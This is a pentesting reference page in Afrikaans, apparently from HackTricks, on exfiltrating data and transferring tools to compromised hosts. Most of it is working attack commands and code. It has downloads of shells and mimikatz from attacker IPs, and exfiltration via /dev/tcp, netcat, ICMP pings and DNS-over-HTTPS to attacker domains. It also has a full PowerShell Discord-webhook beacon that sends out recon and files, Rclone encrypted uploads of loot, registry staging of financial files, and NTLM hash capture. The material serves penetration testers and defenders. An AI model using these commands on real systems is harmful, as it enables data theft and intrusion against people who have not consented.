# <span class="translation-source-anchor" id="exfiltration"></span>Eksfiltrasie

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Vir ’n end-tot-end-voorbeeld van hoe om buit in `C:\Users\Public` te stoor en dit met Rclone te eksfiltreer om wettige rugsteun na te boots, hersien die werkvloei hieronder.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Domeine wat dikwels gewitlys word om inligting te eksfiltreer

Gaan na [https://lots-project.com/](https://lots-project.com/) om domeine te vind wat dikwels gewitlys word en misbruik kan word

## <span class="translation-source-anchor" id="copypaste-base64"></span>Kopieer\&Plak Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Laai lêers op

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer wat GET- en POST-versoeke druk (ook opskrifte)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Python-module [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**HTTPS-bediener**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

As uitgaande verkeersbeheer ingestel is om klassieke **TCP/443**-inspeksie toe te pas, maar **UDP/443** toelaatbaar behandel, kan die afdwing van **HTTP/3** die oordrag na **QUIC** verskuif in plaas van TLS-oor-TCP. Die aanvaller se eindpunt benodig inheemse HTTP/3-ondersteuning (byvoorbeeld ’n omgekeerde instaanbediener of oplaaieindpunt wat reeds `Alt-Svc: h3` adverteer).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

’n Navorsingsartikel uit 2025 (QUIC-Exfil) het bevind dat QUIC se geënkripteerde opskrifte en dinamiese adresveranderings opsporing van data-uitvoer op brandmuurvlak moeiliker kan maak as TLS- of DNS-gebaseerde kanale, en het ’n metode met ’n bediener-voorkeuradres gedemonstreer wat data-uitvoer as ’n migrasie van ’n bedienerkantverbinding vermom.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Vooraf ondertekende / gedelegeerde oplaaie na objekberging

Wanneer jy ’n kortlewende **getekende URL** kan skep of bekom, benodig die slagoffer slegs ’n gewone HTTPS-kliënt. Dit vermy die installering van wolk-SDK’s of langlewende geloofsbriewe op die gasheer.<sup>[[8]](#references)</sup> Dit kan ook inskakel by algemene objekbergingsverkeer.

**Linux / macOS (AWS S3 vooraf ondertekende `PUT`)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 vooraf ondertekende `PUT`)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure Blob SAS-URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notas:
- Vooraf-ondertekende URL's / SAS-tokens beperk gewoonlik die **pad**, **HTTP-metode** en **vervaltyd**.<sup>[[8]](#references)[[10]](#references)</sup>
- Vir Azure Blob `Put Blob` is `x-ms-blob-type: BlockBlob` verpligtend.<sup>[[10]](#references)</sup>
- Hierdie patroon werk goed met `curl`, `Invoke-WebRequest` of enige pasgemaakte implantaat wat 'n rou HTTPS-`PUT` kan uitvoer.

### goshs

[goshs](https://github.com/patrickhener/goshs) is 'n enkelbinêre plaasvervanger vir `python3 -m http.server`.<sup>[[4]](#references)</sup>
Dit ondersteun oplaai, aflaai, WebDAV, SFTP, SMB, TLS, verifikasie, deel-skakels en OOB-samewerkingsfunksies (DNS, SMTP, NTLM-hashvaslegging).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhooks (Discord/Slack/Teams) vir C2 en data-eksfiltrasie

Webhooks is HTTPS-eindpunte wat slegs skryf, JSON en opsionele lêeronderdele aanvaar. Hulle word algemeen op vertroude SaaS-domeine toegelaat en vereis geen OAuth/API-sleutels nie, wat hulle nuttig maak vir seinering en eksfiltrasie met min wrywing.<sup>[[5]](#references)[[6]](#references)</sup>

Sleutelidees:
- Eindpunt: Discord gebruik https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data met ’n onderdeel genaamd payload_json wat {"content":"..."} bevat, en opsionele lêeronderdeel(dele) genaamd file.
- Operateur-luspatroon: periodieke seinering -> gidsverkenning -> geteikende lêereksfiltrasie -> verkenningsstorting -> slaap. HTTP 204 NoContent/200 OK bevestig aflewering.

PowerShell-PoC (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notas:
- Soortgelyke patrone geld vir ander samewerkingsplatforms (Slack/Teams) wat hul inkomende webhooks gebruik; pas die URL en JSON-skema dienooreenkomstig aan.
- Sien die verwante bladsy hieronder vir DFIR van Discord Desktop-kasartefakte en herstel van webhooks/API.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Registerartefakte as ’n terugkeerkanaal

Wanneer kode reeds in ’n bou- of dokumentasiewerker uitgevoer word en by ’n pakketregister kan aanmeld, kan die register self ’n terugkeerkanaal wees. In die GemStuffer-voorbeelde het een loonvrag ’n **nuwe gem** met opgehaalde responslêers gebou en probeer om dit deur RubyGems se `/api/v1/gems` te stoot; ’n ander het die opgehaalde respons in `README.md` geskryf, sy `.yardopts`-laaier verwyder en probeer om ’n **nuwe weergawe van dieselfde gem** te publiseer. Dit verskil van ’n installasietyd-haak en vereis ’n geldige publiseerbewys en uitgaande toegang tot die register.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

’n Tweede variant het die register se **webhook-opstelling as berging** gebruik, nie as ’n uitgaande terugroep nie. Dit het ’n respons met zlib saamgepers, dit met URL-veilige Base64 geënkodeer, die opvulling verwyder en dit in genommerde URL-segmente van hoogstens 220 karakters verdeel. Met ’n sleutel wat toegelaat word om webhooks te bestuur, aanvaar `POST /api/v1/web_hooks` die velde `gem_name` en `url`; `GET /api/v1/web_hooks.json` lys die gestoorde URL’s vir daardie rekening. Genommerde segmente plus ’n eindmerker stel ’n gemagtigde leser in staat om die data te herkonstrueer. Die voorbeeld se `example.com`-gasheer was slegs ’n plekhouer binne die gestoorde waarde, nie bewys van ’n werkende C2-eindpunt of suksesvolle aflewering nie.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Vir die aanvanklike [YARD `.yardopts`-uitvoeringspad](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds) is die registerkanaal slegs ’n moontlikheid ná uitvoering. ’n Suksesvolle `POST` of ’n artefak wat later leesbaar is, moet afsonderlik waargeneem word; die aangehaalde voorbeelde toon hoofsaaklik pogings tot publisering en registrasie.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Windows-registerwaardes vir voorbereiding en terugsending

Met kode-uitvoering op ’n Windows-gasheer en toestemming om ’n HKLM-sleutel te skryf, kan lêerinhoud in `REG_SZ`-waardes voorberei word in plaas van in afsonderlike lêers. In die gerapporteerde werkvloei het PowerShell tot 40 lêers volgens uitbreiding en grootte gekies, dit Base64-geënkodeer en elke oorspronklike pad en geënkodeerde inhoud in ’n genommerde waarde onder `HKLM:\SOFTWARE` gestoor. Dit het ook ’n telwaarde geskryf. Dit is **plaaslike voorbereiding**, nie eksfiltrasie deur die register self nie; die verslag beskryf afsonderlike SMB-kopieë en ’n HTTP-oplaai.<sup>[[15]](#references)</sup>

Dieselfde verslag beskryf ’n afsonderlike poging met rugsteunaanmeldbewyse wat via DCOM/CIM uitgevoer is en Remote Registry gebruik het om resultate van `HKLM\SOFTWARE\VC31` terug te stuur. Die uitkoms daarvan was onbekend. Die verkorte voorbeeld hieronder illustreer die patroon om finansiële lêers voor te berei, nie daardie vroeëre terugsendingsroete nie.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Die waardename is arbitrêr. In hierdie patroon neem die teller toe **voordat** die gekodeerde-grootte-kontrole uitgevoer word. Die gerapporteerde skrip het ook skryffoute onderdruk. `FINCOUNT` teken dus lêers aan wat oorweeg is, nie noodwendig waardes wat geskryf is nie; kontroleer watter waardes werklik bestaan.<sup>[[15]](#references)</sup> Sien [Impacket WMI-uitsetherwinning](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval) vir ’n ander terugkeerpad.

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (eksfiltrasie na wolk-/objekberging)

Moderne aanvallers **stoor buit dikwels eers plaaslik** en gebruik dan [Rclone](https://rclone.org/) om die oordrag soos ’n gewone rugsteun- of sinkroniseringstaak te laat lyk. ’n Praktiese patroon is:

1. ’n Gewone remote (`s3`, `webdav`, `drive`, `mega`, ...)
2. ’n `crypt`-omhulsel sodat **inhoud en lêername aan die kliëntkant geënkripteer word**
3. ’n Opsionele `chunker`-omhulsel as die verskaffer objekgroottebeperkings afdwing of jy kleiner oplaai-eenhede wil hê

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notas:
- `crypt` kan sowel lêerinhoud as -name enkripteer.<sup>[[3]](#references)</sup>
- `chunker` verdeel groot lêers deursigtig in stukke en stel hulle weer saam wanneer dit afgelaai word.<sup>[[11]](#references)</sup>
- `rclone.conf` stoor `crypt`-geheime in ’n **verduisterde** vorm, nie as sterk beskerming van data in rus nie.<sup>[[3]](#references)</sup> Vir kortstondige bedrywighede, verkies ’n toegewyde tydelike konfigurasie en verwyder dit daarna. As jy dit langer moet hou, verkies geënkripteerde konfigurasiehantering (`RCLONE_CONFIG_PASS` / `--password-command`) bo om ’n gewone `rclone.conf` op skyf te laat staan.<sup>[[11]](#references)</sup>
- As die teiken reeds **OneDrive**, **Google Drive** of **Dropbox** sinkroniseer, kan die kopiëring van buit na die gesinkroniseerde gids inskakel by ’n reeds goedgekeurde kliënt, pleks daarvan om ’n nuwe oordragbinêre lêer te plaas.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>FTP-bediener (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>FTP-bediener (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>FTP-bediener (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Windows**-kliënt

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali as bediener

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Of skep ’n SMB-deel **met Samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) is ’n enkelbinêre alternatief wat lêers oor SMB bedien en NTLM-hashes van kliënte wat verbind vaslê.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Die aanvaller moet SSHd laat loop.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

As die slagoffer SSH het, kan die aanvaller ’n gids vanaf die slagoffer op die aanvaller se stelsel monteer.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Laai lêer van slagoffer af

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Laai lêer na slagoffer op

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

dankie aan **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS oor HTTPS (DoH)

As klassieke UDP/53-DNS raserig is of geblokkeer word, maar uitgaande HTTPS oor die algemeen toegelaat word, kan die gewone DNS-etiket-eksfiltrasiepatroon in **DoH**-versoeke na ’n openbare resolver verpak word. Hou elke etiket ruim onder die DNS-limiet van 63 grepe en gebruik ’n DNS-veilige alfabet soos Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Op die gesaghebbende DNS-bediener vir `exf.attacker.tld`, sorteer die navrae volgens die numeriese voorvoegsel en rekonstrueer die Base32-stroom. Dit hou die vervoer binne HTTPS na die resolver, eerder as klassieke UDP/53-DNS.<sup>[[2]](#references)</sup>

Vir volledige tweerigting-DNS-tonnelgereedskap (`iodine`, `dnscat2`, ens.), kyk na [die tonnelbladsy](tunneling-and-port-forwarding.md).

## **SMTP**

As jy data na ’n SMTP-bediener kan stuur, kan jy ’n SMTP skep om die data met Python te ontvang:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) kan vinnig ’n SMTP-bediener opstel om e-pos-terugroepe tydens OOB-eksfiltrasiescenario’s op te vang.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Ontvange e-posse en terugroepe word direk in die terminaaluitset vertoon.
Kan met die DNS-terugroepbediener gekombineer word vir volledige OOB-dekking:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

By verstek in XP en 2003 (in ander moet dit uitdruklik tydens installasie bygevoeg word)

In Kali, **begin die TFTP-bediener**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**TFTP-bediener in Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Koppel in **victim** aan die Kali-bediener:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Laai 'n lêer af met 'n PHP-eenreël-opdrag:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Slagoffer**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Die program `debug.exe` laat nie net inspeksie van binêre lêers toe nie, maar het ook die **vermoë om hulle uit heksadesimale data te herbou**. Dit beteken dat `debug.exe` die binêre lêer kan genereer deur heksadesimale data van ’n binêre lêer te verskaf. Dit is egter belangrik om daarop te let dat debug.exe ’n **beperking het en slegs lêers tot 64 kb groot kan saamstel**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Dan kopieer en plak die teks in die windows-shell, en ’n lêer met die naam nc.exe sal geskep word.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Lêers na Windows oordra](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt`-backend](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord as ’n C2 en die kasbewyse wat agtergelaat is](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord-webhooks – Voer webhook uit](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord-forensiese suite (kasontleder)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Laai voorwerpe op met voorafondertekende URL’s - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Ontginning van QUIC se Server Preferred Address-funksie om data-eksfiltrasieaanvalle uit te voer](https://arxiv.org/abs/2505.05292)
- [10] [Plaas Blob (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Rclone-dokumentasie](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – Ondersoek van RubyGems en RubyDoc](https://www.rubyhack.ai/)
- [13] [JFrog Security Research – Ontleding van GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – Gem- en webhook-metodes](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM tref Europese skole](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)

{{#include ../banners/hacktricks-training.md}}
